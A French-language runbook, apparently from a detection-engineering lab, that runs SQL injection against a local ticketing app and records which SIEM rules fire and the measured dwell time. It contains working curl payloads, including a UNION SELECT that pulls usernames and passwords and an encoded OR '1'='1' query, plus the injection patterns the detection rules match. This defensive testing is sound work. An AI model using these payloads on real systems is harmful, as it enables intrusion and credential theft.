# Runbook -- Injection SQL

- Attack Plan : `attacks/attack-plan-02-sqli.md`
- Script : `attacks/scenario-02-sqli.sh`
- Dernière exécution : 2026-10-29, pile locale

## Pré-requis

- Pile démarrée. Variable facultative : `ATTACKER_IP` (défaut 203.0.113.20).

## Commandes

```bash
./attacks/scenario-02-sqli.sh

# Équivalent manuel (après login, cookie dans cookies.txt) :
curl -s -b cookies.txt -A 'sqlmap/1.8' -H 'X-Forwarded-For: 203.0.113.20' \
  --data-urlencode "search=' UNION SELECT username,password,role,1,1,1,1,1 FROM users--" \
  http://localhost:3000/tickets/search

curl -s -b cookies.txt -A 'sqlmap/1.8' \
  'http://localhost:3000/tickets?status=open%27%20OR%20%271%27%3D%271'
```

## Observations

- `POST /tickets/search` : 3 payloads (`' OR 1=1--`, UNION d'exfiltration des
  `users`, `x' AND 1=2--`). Le body est journalisé dans `body` (secrets masqués).
- `GET /tickets` : 2 payloads encodés dans la query string (`%27`, `%20`, `%3b`).
- L'injection UNION renvoie les lignes de la table `users` dans la réponse HTML
  (exfiltration réelle) : la vulnérabilité applicative est confirmée.

## Alertes déclenchées

| rule.id | level | description | MITRE |
|---|---|---|---|
| 100201 | 10 | injection SQL dans le body de /tickets/search | T1190 |
| 100200 | 10 | injection SQL dans la query de /tickets | T1190 |

Confirmation (extrait réel) :

```
→ règle 100201 : 5 alerte(s), seuil atteint en 2 s
→ règle 100200 : 2 alerte(s)
rule.id=100201 level=10 mitre=['T1190']
description: SupportDesk: injection SQL dans le body de /tickets/search depuis 203.0.113.20
source_ip=203.0.113.20  event_type=ticket_search
```

**Dwell time mesuré** : ~2 s.

## Points d'attention

- `query` et `body` sont journalisés **bruts** : la règle couvre clair et formes
  encodées (`'`/`%27`, `--`/`%2d%2d`, `UNION SELECT`, `OR 1=1`).
- Une injection qui casse la requête SQL produit une 500 → `server_error` sur
  `/tickets` → règle **100210** (level 7).

## Remédiation (pour mémoire)

Requêtes paramétrées (prepared statements), validation d'entrée, principe du
moindre privilège sur le compte base de données.
